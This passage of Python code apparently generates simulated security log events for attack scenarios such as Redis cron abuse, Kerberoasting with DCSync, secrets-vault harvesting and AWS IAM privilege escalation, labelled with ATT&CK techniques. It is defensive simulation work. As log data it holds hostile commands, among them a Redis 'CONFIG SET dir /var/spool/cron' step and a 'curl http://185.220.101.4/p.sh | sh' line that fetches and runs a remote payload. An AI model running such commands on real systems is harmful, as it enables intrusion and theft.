                    "10.40.2.15", "redis", "redis_cache",
                    {"cache_engine": "redis", "command": "CONFIG SET dir /var/spool/cron", "key": "dir", "duration_ms": 2},
                    preferred_asset_types=(AssetType.CACHE, AssetType.DATABASE),
                )
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.DB_AUDIT, start_ts + timedelta(seconds=25),
                    corr_id, _next_step(), "Collection", "T1552",
                    "redis_session_dump", "keys_dump", "success", Severity.CRITICAL,
                    "10.40.2.15", "redis", "redis_cache",
                    {"cache_engine": "redis", "command": "KEYS session:*", "key": "session:admin", "duration_ms": 14},
                    preferred_asset_types=(AssetType.DATABASE, AssetType.CACHE),
                )
            )
        if topo.has_any_log_source(LogSourceType.EDR_PROCESS):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=50),
                    corr_id, _next_step(), "Execution", "T1059",
                    "redis_cron_rce_spawn", "process_create", "success", Severity.CRITICAL,
                    "10.40.2.15", "linux_edr", "cache_node",
                    {"parent_process": "redis-server", "process_name": "sh", "command_line": "sh -c 'curl http://185.220.101.4/p.sh | sh'", "os_type": "linux"},
                    preferred_asset_types=(AssetType.VM_SERVER, AssetType.EDR),
                )
            )

    elif scenario == "ad_kerberoasting_dcsync":
        if topo.has_any_log_source(LogSourceType.IAM_AUDIT):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts,
                    corr_id, _next_step(), "Credential Access", "T1558.003",
                    "kerberoasting_tgs_request", "KerberosTGSRequest", "alert", Severity.HIGH,
                    "10.60.0.10", "microsoft_ad", "corp_ad",
                    {"api_operation": "KerberosTGSRequest", "ticket_encryption": "RC4-HMAC", "spn": "MSSQLSvc/db01.corp.local:1433", "domain": domain.corporate_domain.upper()},
                    preferred_asset_types=(AssetType.ACTIVE_DIRECTORY, AssetType.IDP_SSO, AssetType.IAM),
                )
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=35),
                    corr_id, _next_step(), "Credential Access", "T1003.006",
                    "ad_dcsync_replication", "DS-Replication-Get-Changes-All", "alert", Severity.CRITICAL,
                    "10.60.0.10", "microsoft_ad", "corp_ad",
                    {"api_operation": "DS-Replication-Get-Changes-All", "target_object": "krbtgt", "domain": domain.corporate_domain.upper()},
                    preferred_asset_types=(AssetType.IAM, AssetType.ACTIVE_DIRECTORY, AssetType.IDP_SSO),
                )
            )
        if topo.has_any_log_source(LogSourceType.IDP_AUTH):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IDP_AUTH, start_ts + timedelta(seconds=70),
                    corr_id, _next_step(), "Lateral Movement", "T1078",
                    "privileged_domain_logon", "user_login", "success", Severity.HIGH,
                    "10.60.0.15", "okta", "corp_idp",
                    {"auth_protocol": "Kerberos", "logon_type": 3, "target_user": "domain_admin"},
                    preferred_asset_types=(AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY),
                )
            )

    elif scenario == "secrets_vault_credential_harvest":
        if topo.has_any_log_source(LogSourceType.CLOUD_AUDIT):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts,
                    corr_id, _next_step(), "Credential Access", "T1555",
                    "vault_bulk_secret_read", "secretsmanager:BatchGetSecretValue", "success", Severity.HIGH,
                    "10.30.0.20", "aws_secretsmanager", "secrets_vault",
                    {"api_operation": "secretsmanager:BatchGetSecretValue", "secret_ids_accessed": ["prod/db", "prod/jwt", "prod/stripe"], "region": "ap-northeast-2"},
                    preferred_asset_types=(AssetType.SECRETS_MANAGER, AssetType.IAM, AssetType.KUBERNETES),
                )
            )
        if topo.has_any_log_source(LogSourceType.IAM_AUDIT):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=30),
                    corr_id, _next_step(), "Privilege Escalation", "T1078.004",
                    "stolen_role_assume", "sts:AssumeRole", "success", Severity.CRITICAL,
                    "10.60.0.20", "aws_iam", "cloud_iam",
                    {"api_operation": "sts:AssumeRole", "assumed_role": "arn:aws:iam::123456789012:role/AdminBreakGlass"},
                    preferred_asset_types=(AssetType.IAM, AssetType.SECRETS_MANAGER),
                )
            )
        if topo.has_any_log_source(LogSourceType.STORAGE_ACCESS):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.STORAGE_ACCESS, start_ts + timedelta(seconds=60),
                    corr_id, _next_step(), "Collection", "T1530",
                    "vault_pivot_s3_access", "GetObject", "success", Severity.HIGH,
                    "10.40.1.10", "aws_s3", "data_bucket",
                    {"bucket": "prod-backups", "object_key": "db/nightly_dump.sql.gz", "bytes_transferred": 52428800},
                    preferred_asset_types=(AssetType.OBJECT_STORAGE,),
                )
            )

    elif scenario == "cloud_iam_privilege_escalation":
        if topo.has_any_log_source(LogSourceType.IAM_AUDIT):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts,
                    corr_id, _next_step(), "Discovery", "T1087.004",
                    "iam_policy_enumeration", "iam:ListAttachedUserPolicies", "success", Severity.MEDIUM,
                    "10.60.0.10", "aws_iam", "cloud_iam",
                    {"api_operation": "iam:ListAttachedUserPolicies", "target_user": actor.username},
                    preferred_asset_types=(AssetType.IAM, AssetType.IDP_SSO),
                )
            )
        if topo.has_any_log_source(LogSourceType.CLOUD_AUDIT):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=30),
                    corr_id, _next_step(), "Privilege Escalation", "T1098",
                    "iam_passrole_escalation", "iam:PutRolePolicy", "success", Severity.CRITICAL,
                    "10.60.0.10", "aws_iam", "cloud_iam",
                    {"api_operation": "iam:PutRolePolicy", "policy_document": '{"Effect":"Allow","Action":"*","Resource":"*"}'},
                    preferred_asset_types=(AssetType.IAM, AssetType.SECRETS_MANAGER, AssetType.KUBERNETES),
                )
            )
        if topo.has_any_log_source(LogSourceType.STORAGE_ACCESS):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.STORAGE_ACCESS, start_ts + timedelta(seconds=60),
                    corr_id, _next_step(), "Collection", "T1530",
                    "escalated_s3_exfil", "GetObject", "success", Severity.CRITICAL,
                    "10.40.1.10", "aws_s3", "data_bucket",
                    {"bucket": "corp-sensitive-exports", "object_key": "finance/ledger_2026.csv", "bytes_transferred": 41943040},
                    preferred_asset_types=(AssetType.OBJECT_STORAGE,),
                )
            )

    else:
        return False
    return True
